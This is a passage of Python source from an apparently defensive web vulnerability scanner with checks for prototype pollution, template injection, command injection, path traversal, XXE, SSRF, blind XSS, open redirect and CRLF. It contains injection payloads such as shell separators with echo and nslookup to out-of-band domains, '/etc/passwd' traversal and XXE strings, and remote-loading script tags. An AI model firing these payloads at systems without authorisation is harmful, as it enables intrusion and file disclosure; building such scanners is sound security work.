# -- server-side prototype pollution -------------------------------------------------------
SSPP_WARNING = ("WARNING: the scan changed the server's state (Object.prototype of the running process). "
                "A reset request was sent; {reset}. Restart the application if the change persists.")
_PROTO_FORMS = (("__proto__", lambda props: {"__proto__": props}),
                ("constructor.prototype", lambda props: {"constructor": {"prototype": props}}))
_BROKEN_JSON = b'{"bw":"x",'


def _is_json(text: str) -> bool:
    try:
        json.loads(text)
        return True
    except ValueError:
        return False


def _indented(text: str, n: int) -> bool:
    """Pretty-printed JSON whose top-level keys sit exactly ``n`` spaces in."""
    return bool(re.search(r"\n {%d}(?! )\S" % n, text)) and _is_json(text)


async def check_sspp(c: Ctx, ip: InsertionPoint) -> None:
    """Harmless detection (PortSwigger): ``json spaces`` changes the indentation of later JSON
    responses; ``status`` changes the status of a deliberately broken JSON body. Every
    probe is reverted. Run serially, once per request, with nothing else of the scan on
    the wire."""
    from blackwall import config
    try:
        orig = json.loads(c.base.body)
    except ValueError:
        return
    if not isinstance(orig, dict):
        return

    def poisoned(wrap, props: dict) -> bytes:
        return json.dumps({**orig, **wrap(props)}).encode("utf-8")

    async def pollute(wrap, props: dict, probe: bytes, clean) -> Optional[tuple[Optional[Resp], Resp, bool]]:
        """Pollute, send ``probe``, reset, send ``probe`` again: (answer while polluted, answer after the reset, the
        reset is verified). A polluting request without an answer may still have worked, so it is reset too (the first
        answer is then None). None: the polluting request was never sent."""
        r1 = await c.send_body(poisoned(wrap, props))
        if r1.error in (CANCELLED, config.BLOCKED_REASON):
            return None
        seen = None
        try:
            if not r1.error:
                seen = await c.send_body(probe)
        finally:
            await c.send_body(poisoned(wrap, dict.fromkeys(props, "")), cleanup=True)
            after = await c.send_body(probe, cleanup=True)
        return seen, after, not after.error and clean(after)

    def unverified(label: str, after: Resp) -> None:
        c.log(f"sspp: {label} of {c.base.url} was polluted and a reset was sent, but the reset could not be verified "
              f"({after.error or f'status {after.status}'}): restart the application if it behaves oddly")

    # A. json spaces ------------------------------------------------------------------
    n = random.randint(5, 10)                      # JSON.stringify caps the indent at 10
    if _is_json(c.baseline.text) and not _indented(c.baseline.text, n):
        for label, wrap in _PROTO_FORMS:
            got = await pollute(wrap, {"json spaces": n}, c.base.body,
                                lambda r: _is_json(r.text) and not _indented(r.text, n))
            if got is None:
                return
            seen, after, restored = got
            if seen is not None and _indented(seen.text, n):
                reset = ("the indentation went back to normal" if restored
                         else "the indentation did NOT go back to normal" if _indented(after.text, n)
                         else "whether the indentation went back to normal could NOT be verified")
                c.report("sspp", ip, poisoned(wrap, {"json spaces": n}).decode()[:300],
                         f"{label}: after the polluting request, the unmodified request returned JSON "
                         f"indented by {n} spaces (baseline: not indented).\n" + SSPP_WARNING.format(reset=reset),
                         seen, "firm")
                return
            if not restored:
                unverified(label, after)
            if seen is None:
                return
    # B. status ----------------------------------------------------------------------------
    s0 = await c.send_body(_BROKEN_JSON)
    if s0.error or s0.status is None or s0.status == 555:
        return
    for label, wrap in _PROTO_FORMS:
        got = await pollute(wrap, {"status": 555, "statusCode": 555}, _BROKEN_JSON, lambda r: r.status != 555)
        if got is None:
            return
        seen, after, restored = got
        if seen is not None and seen.status == 555:
            reset = (f"the error status went back to {after.status}" if restored
                     else "the error status did NOT go back to normal" if after.status == 555
                     else "whether the error status went back to normal could NOT be verified")
            c.report("sspp", ip, poisoned(wrap, {"status": 555}).decode()[:300],
                     f"{label}: a broken JSON body answered {s0.status} before and {seen.status} after the "
                     f"polluting request.\n" + SSPP_WARNING.format(reset=reset), seen, "firm")
            return
        if not restored:
            unverified(label, after)
        if seen is None:
            return


# -- AngularJS client-side template injection ----------------------------------------------
_ANGULAR_PAGE = re.compile(r"(?i)\b(?:data-|x-)?ng[-:]app\b|angular(?:\.min)?\.js|angularjs")
_NG_APP_TAG = re.compile(r"(?i)<[a-z][^>]*\b(?:data-|x-)?ng[-:]app\b[^>]*>")
_RENDER_JS = ("(function(){var c=document.body?document.body.cloneNode(true):null;if(!c)return '';"
              "c.querySelectorAll('script,style,textarea,noscript').forEach(function(e){e.remove()});"
              "return c.textContent;})()")


def render_text(url: str, proxy: str, timeout: float = 15.0) -> str:
    """Text of ``url`` after headless Chromium (through Blackwall's proxy) has run its scripts."""
    from blackwall import cdp
    with cdp.Browser(proxy, timeout=timeout + 10) as b:
        s = b.new_page()
        mark = b.mark()
        b.call("Page.navigate", {"url": url}, s)
        b.wait_event("Page.loadEventFired", s, mark, timeout)
        time.sleep(1.0)                              # AngularJS bootstraps after DOMContentLoaded
        res = b.call("Runtime.evaluate", {"expression": _RENDER_JS, "returnByValue": True}, s)
    return str(res.get("result", {}).get("value") or "")


SLOW_SCAN = object()   # render() result: skipped because the scan is paced (delay_ms > 0)
_LOGIN_PAGE = re.compile(r"(?i)\b(?:log\s?in|sign\s?in|password|giriş|şifre)\b")


def _make_renderer(job: dict) -> Callable[[str], Awaitable[Optional[str]]]:
    async def render(url: str) -> Optional[str]:
        from blackwall import browser, config
        if job.get("delay_ms"):
            return SLOW_SCAN       # the user asked for a slow scan: Chromium's own requests would ignore the pace
        if job.get("state", "running") != "running":
            return None
        try:
            port = int(os.environ.get("PROXY_PORT", "8080"))
            if not browser.find_browser() or not config.host_in_strict_scope(urlsplit(url).hostname or "", job["scope"]):
                return None
            with socket.create_connection(("127.0.0.1", port), timeout=1):
                pass
            return await asyncio.to_thread(render_text, url, f"http://127.0.0.1:{port}")
        except Exception:  # noqa: BLE001 — no browser / proxy / render: the finding stays tentative
            return None
    return render


async def check_csti(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    if canary not in r.text or _not_markup(r) or not (_ANGULAR_PAGE.search(r.text)
                                                       or _ANGULAR_PAGE.search(c.baseline.text)):
        return
    a, b = random.randint(101, 499), random.randint(501, 997)
    prod, expr = str(a * b), "{{%d*%d}}" % (a, b)
    if prod in c.baseline.text:
        return
    payload = ip.value + expr
    rr = await c.attack(ip, payload)
    if prod in rr.text:
        return                                       # evaluated server side: that is SSTI, not this check
    app = _NG_APP_TAG.search(rr.text)
    where = ""
    for i, m in enumerate(re.finditer(re.escape(expr), rr.text)):
        if i >= 10:
            break
        if xss_context(rr.text, m.start()).kind not in ("html", "attr"):
            continue
        if app and m.start() >= app.start():
            where = "inside the ng-app region"
            break
        if not app and not where:
            where = "AngularJS is loaded but no ng-app was found (manual bootstrap?)"
    if not where:
        return
    ev = f"'{expr}' reflected raw {where}: {_snippet(rr.text, expr, 60)}"
    if ip.kind in ("query", "path") and c.base.method.upper() == "GET" and c.render is not None:
        text = await c.render(build(c.base, ip, payload)[0])
        if text is None:
            ev += "; no browser available to render it, verify by hand"
        elif text is SLOW_SCAN:
            ev += "; not rendered because a request delay is set (slow scan), verify by hand"
        elif prod in text:
            c.report("csti", ip, payload, ev + f"; Chromium rendered it (without a session): {a}*{b} = {prod}", rr, "firm")
            return
        elif _LOGIN_PAGE.search(text) and not _LOGIN_PAGE.search(c.baseline.text):
            ev += (f"; Chromium rendered the page without a session (unauthenticated) and landed on what looks "
                   f"like a login page, so {prod} could not appear: verify by hand while logged in")
        else:
            ev += (f"; Chromium rendered the page without a session (unauthenticated) but {prod} did not appear "
                   f"(CSP / ng-csp / not compiled, or the page needs a login?)")
    else:
        ev += "; not verified in a browser (only GET query/path points are rendered)"
    c.report("csti", ip, payload, ev, rr, "tentative")


async def check_cmdi(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod not in c.baseline.text:
        for sep in (";", "|", "||", "&&", "&", "\n"):
            p = f"{sep}echo $(({a}*{b})){sep if sep != chr(10) else ''}"
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"shell arithmetic {a}*{b} = {prod} returned: {_snippet(r.text, prod, 60)}", r, "firm")
                return
        for p in (f"$(echo $(({a}*{b})))", f"`echo $(({a}*{b}))`", f"&set /a {a}*{b}&"):
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"{a}*{b} = {prod} returned", r, "firm")
                return
        # no shell: the value is split into a program and its arguments, so separators do nothing and the
        # value itself has to be the command
        for p in (f"expr {a} * {b}", f"cmd /c set /a {a}*{b}"):
            r = await c.attack(ip, p)
            if prod in r.text:
                c.report("cmdi", ip, p, f"the value runs as a command: {a}*{b} = {prod} returned", r, "firm")
                return
    # (time-based: check_cmdi_time, run later on its own)
    dom = c.oast_new(f"cmdi {ip.label}")
    if dom:
        for p in (f"||nslookup {dom}||", f";nslookup {dom};", f"$(nslookup {dom})", f"`nslookup {dom}`", f"&nslookup {dom}&"):
            await c.attack(ip, ip.value + p)


async def check_traversal(c: Ctx, ip: InsertionPoint) -> None:
    if _file_hit(c.baseline.text, PASSWD, WININI):
        return
    d = "../" * 8
    payloads: list[tuple[str, bool]] = [
        (d + "etc/passwd", False), ("/etc/passwd", False), ("....//" * 8 + "etc/passwd", False),
        ("..%2f" * 8 + "etc%2fpasswd", True), ("..%252f" * 8 + "etc%252fpasswd", True),
        (d + "etc/passwd%00.png", True), (d + "etc/passwd\x00.png", False),
        ("..\\" * 8 + "windows\\win.ini", False),
    ]
    if "/" in ip.value:   # prefix-preserving: /var/www/images/../../../etc/passwd
        payloads.append((ip.value.rsplit("/", 1)[0] + "/" + d + "etc/passwd", False))
    for p, raw in payloads:
        r = await c.attack(ip, p, raw=raw)
        hit = _file_hit(r.text, PASSWD, WININI)
        if hit:
            c.report("path-traversal", ip, p, f"file content returned: {_snippet(*hit, 40)}", r, "firm")
            return


async def check_xml(c: Ctx, ip: InsertionPoint) -> None:
    """XXE on XML bodies (ip.kind == 'xml')."""
    body = c.base.body.decode("utf-8", "replace")
    decl = re.match(r"\s*<\?xml[^>]*\?>", body)
    prolog, rest = (decl.group(0), body[decl.end():]) if decl else ("", body)
    nodes = list(re.finditer(r">([^<>\s][^<>]*)<", rest))[:6]
    dom = c.oast_new("xxe (body)")
    for m in nodes:
        for system, kind in (("file:///etc/passwd", "file"),) + (((f"http://{dom}/", "oast"),) if dom else ()):
            doc = prolog + f'<!DOCTYPE bw [<!ENTITY bwx SYSTEM "{system}">]>' + rest[:m.start(1)] + "&bwx;" + rest[m.end(1):]
            r = await c.attack(ip, doc, raw=True)
            if kind == "file":
                hit = _file_hit(r.text, PASSWD)
                if hit:
                    c.report("xxe", ip, doc[:300], f"external entity read /etc/passwd: {_snippet(*hit, 40)}", r, "firm")
                    return


async def check_xinclude(c: Ctx, ip: InsertionPoint) -> None:
    p = '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'
    r = await c.attack(ip, p)
    hit = _file_hit(r.text, PASSWD)
    if hit and not _file_hit(c.baseline.text, PASSWD):
        c.report("xinclude", ip, p, f"XInclude read /etc/passwd: {_snippet(*hit, 40)}", r, "firm")


async def check_ssrf(c: Ctx, ip: InsertionPoint) -> None:
    urlish = ip.kind == "header" or URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//", ip.value)
    if not urlish:
        return
    dom = c.oast_new(f"ssrf {ip.label}")
    if dom:
        await c.attack(ip, f"http://{dom}/")
        if ip.kind != "header":
            await c.attack(ip, dom)


async def check_bxss(c: Ctx, ip: InsertionPoint) -> None:
    """Blind / stored XSS: the payload may only run later, in someone else's browser
    (an admin panel, a log viewer). Each payload loads a resource from a unique OAST
    domain; an interaction at the end of the scan is the proof (Burp: stored/blind XSS
    via Collaborator)."""
    if ip.kind == "path":
        return
    dom = c.oast_new(f"bxss {ip.label}")
    if not dom:
        return
    # One request carrying both tags: a stored value is often overwritten by the next
    # probe (last write wins), and a <script> added via innerHTML never loads, so the
    # <img> must travel in the same payload.
    # Protocol-relative URLs: no ':' in the payload, which is a common separator inside
    # values (``user:token`` cookies) and would split the payload apart.
    await c.attack(ip, f"'\"><img src=//{dom}/i><script src=//{dom}/s></script>")


async def check_redirect(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind == "header":
        return
    if not (URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//|^/", ip.value)):
        return
    for p in ("https://bw-redirect.example/", "//bw-redirect.example/", "/\\bw-redirect.example/"):
        r = await c.attack(ip, p)
        loc = r.header("location")
        if r.status and 300 <= r.status < 400 and re.match(r"(?i)^(https?:)?[/\\]{2}bw-redirect\.example", loc):
            c.report("open-redirect-active", ip, p, f"Location: {loc}", r, "firm")
            return


async def check_crlf(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind in ("header", "json", "xml"):
        return
    name = "X-Bw-" + _rand(5)
    for p in (f"%0d%0a{name}:%20injected", f"%0a{name}:%20injected", f"%E5%98%8A%E5%98%8D{name}:%20injected"):
        r = await c.attack(ip, _enc(ip.value) + p, raw=True)
        if r.header(name) == "injected":
            c.report("crlf", ip, ip.value + p, f"response header injected: {name}: injected", r, "firm")
            return


CHECK_FUNCS = {
    "sqli": check_sqli, "xss": check_xss, "ssti": check_ssti, "cmdi": check_cmdi,
    "nosqli": check_nosqli, "csti": check_csti,   # "sspp" runs serially, see scan_request
    "traversal": check_traversal, "ssrf": check_ssrf, "bxss": check_bxss, "redirect": check_redirect, "crlf": check_crlf,
}


# -- the scan job ---------------------------------------------------------------------------
async def scan_request(job: dict, base: Base, send, report, oast_new) -> None:
    """Scan one base request: baseline, every insertion point through the checks in
    parallel, then the time-based checks one request at a time."""
    b1 = await send(base.url, base.headers, base.body)
    if b1.error:
        job["log"].append(f"baseline failed for {base.url}: {b1.error}")
        return
    b2 = await send(base.url, base.headers, base.body)
    found: set[tuple[str, str]] = set()

    def report_hit(itype, ip, *args, **kwargs):
        found.add((ip.label, itype))
        report(itype, ip, *args, **kwargs)

    ctx = Ctx(base=base, send=send, report=report_hit, oast_new=oast_new, baseline=b1, baseline2=b2,
              stable=similar(b1, b2), sleep_s=job["sleep_s"], time_checks=job["time_checks"],
              render=_make_renderer(job), log=job["log"].append)
    if not ctx.stable:
        job["log"].append(f"unstable response (boolean checks skipped): {base.url}")
    points = insertion_points(base, tuple(job["insertion_points"]), job.get("headers") or ())
    if base.body and "body" in job["insertion_points"] and not any(
            p.kind in ("body", "json", "multipart", "xml") for p in points):
        job["log"].append(f"no field found in the request body ({base.ctype or 'no Content-Type'}), it is not tested: "
                          f"{base.url}")
    if job.get("points"):
        # Burp "Scan selected insertion point": only the chosen points (by label). Probing
        # neighbouring points too can overwrite a stored value before it is rendered.
        wanted = set(job["points"])
        points = [p for p in points if p.label in wanted]
        if not points:
            job["log"].append(f"none of the selected insertion points exist in {base.url}")
    job["points_total"] += len(points)
    sem = asyncio.Semaphore(job["concurrency"])

    async def one(ip: InsertionPoint) -> None:
        async with sem:
            if job["state"] != "running":
                return
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label}"
            try:
                if ip.kind == "xml":
                    if "xxe" in job["checks"]:
                        await check_xml(ctx, ip)
                else:
                    for name in job["checks"]:
                        if job["state"] != "running":
                            return
                        if name == "xxe":
                            if ip.kind not in ("header", "cookie"):
                                await check_xinclude(ctx, ip)
                            continue
                        if name == "sspp" or (name == "traversal" and ip.kind == "header"):
                            continue
                        await CHECK_FUNCS[name](ctx, ip)
                await _run_plugins(job, ctx, ip, report_hit)
            except Exception as exc:  # noqa: BLE001 — one point failing must not stop the scan
                job["log"].append(f"{ip.label}: {type(exc).__name__}: {exc}")
            finally:
                job["points_done"] += 1

    await asyncio.gather(*(one(ip) for ip in points))
    await _scan_sspp(job, ctx, points)
    await _scan_timing(job, ctx, [ip for ip in points if ip.kind != "xml"], found)


async def _scan_sspp(job: dict, ctx: Ctx, points: list[InsertionPoint]) -> None:
    """Prototype pollution changes server state: once per JSON request, serially, after the rest."""
    ip = next((p for p in points if p.kind == "json" and not p.layers), None)
    if "sspp" not in job["checks"] or ip is None or job["state"] != "running":
        return
    job["current"] = f"{ctx.base.method} {urlsplit(ctx.base.url).path} · server-side prototype pollution"
    try:
        await check_sspp(ctx, ip)
    except Exception as exc:  # noqa: BLE001
        job["log"].append(f"sspp: {type(exc).__name__}: {exc}")


async def _scan_timing(job: dict, ctx: Ctx, points: list[InsertionPoint], found: set) -> None:
    """Time-based checks, serially, with nothing else of this scan on the wire."""
    names = [n for n in TIME_CHECK_FUNCS if n in job["checks"]]
    if not (ctx.time_checks and names and points) or job["state"] != "running":
        return
    base = ctx.base
    job["current"] = f"{base.method} {urlsplit(base.url).path} · timing baseline"
    samples = []
    for _ in range(TIMING_SAMPLES):
        r = await ctx.send(base.url, base.headers, base.body)
        if r.error:
            job["log"].append(f"timing baseline failed for {base.url}: {r.error} (time-based checks skipped)")
            job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
            return
        samples.append(r.elapsed)
    if timing_too_noisy(samples, ctx.sleep_s):
        job["log"].append(f"latency too noisy for time-based checks on {base.url}: "
                          f"spread {max(samples) - min(samples):.2f}s over {TIMING_SAMPLES} samples (skipped)")
        job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
        return
    ctx.timing_base = statistics.median(samples)
    for ip in points:
        for name in names:
            if job["state"] != "running":
                return
            if (ip.label, name) in found:
                continue
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label} · {name} timing"
            try:
                await TIME_CHECK_FUNCS[name](ctx, ip)
            except Exception as exc:  # noqa: BLE001
                job["log"].append(f"{ip.label} ({name} timing): {type(exc).__name__}: {exc}")


class _PluginPoint:
    """plugin_api.ScanPoint for one insertion point (see plugin_api.py)."""

    def __init__(self, ctx: "Ctx", ip: InsertionPoint, plugin, report) -> None:
        self._ctx, self._ip, self._plugin, self._report = ctx, ip, plugin, report
        self.kind, self.name, self.value = ip.kind, ip.name, ip.value
        self.url = ctx.base.url
        self.baseline = ctx.baseline

    async def send(self, value: str, raw: bool = False) -> Resp:
        return await self._ctx.attack(self._ip, value, raw)

    def report(self, issue, resp: Optional[Resp] = None) -> None:
        from blackwall import plugins
        t = plugins.register_issue_type(self._plugin, issue)
        self._report(t, self._ip, issue.detail or "", issue.evidence or "", resp, issue.confidence or "firm")


async def _run_plugins(job: dict, ctx: "Ctx", ip: InsertionPoint, report) -> None:
    from blackwall import plugins
    for p in plugins.active_plugins():
        if job["state"] != "running":
            return
        try:
            await p.active_check(_PluginPoint(ctx, ip, p, report))
        except Exception as exc:  # noqa: BLE001 — a plugin must not stop the scan
            plugins._fail(p, "active_check", exc)
        plugins._flush_logs(p)


_KEY_MAX_NAMES = 200           # JSON key paths of one body that go into its request key


def _json_names(node: Any, path: str, depth: int, out: set[str]) -> None:
    """Key paths of a JSON document. List positions are left out and ids or numbers inside a key are masked, so an
    object keyed by id is one shape, not one per id."""
    if isinstance(node, dict):
        items = [(f"{path}.{mask_dynamic(k)}", v) for k, v in node.items()]
    else:
        items = [(path + "[]", v) for v in node] if isinstance(node, list) else []
    for name, v in items:
        if len(out) >= _KEY_MAX_NAMES or depth > JSON_MAX_DEPTH:
            return
        out.add(name)
        _json_names(v, name, depth + 1, out)


def request_key(method: str, url: str, body: bytes, ctype: str) -> str:
    """Same endpoint (scheme, host, port, path) + same parameter names = same scan target."""
    sp = urlsplit(url)
    names = sorted(k for k, _ in parse_qsl(sp.query, keep_blank_values=True))
    fields: list[str] = []
    if body and "json" in ctype:
        found: set[str] = set()
        try:
            _json_names(json.loads(body), "", 0, found)
        except (ValueError, RecursionError):
            pass
        fields = sorted(found)
    elif body and "multipart/form-data" in ctype:
        fields = sorted(p[0] for p in _multipart_parts(body))
    elif body and "x-www-form-urlencoded" in ctype:
        fields = sorted(k for k, _ in parse_qsl(body.decode("utf-8", "replace"), keep_blank_values=True))
    host = sp.netloc.rpartition("@")[2].lower().removesuffix({"http": ":80", "https": ":443"}.get(sp.scheme, "\0"))
    return f"{method.upper()} {sp.scheme}://{host}{sp.path}?{'&'.join(names)} {'&'.join(fields)}"
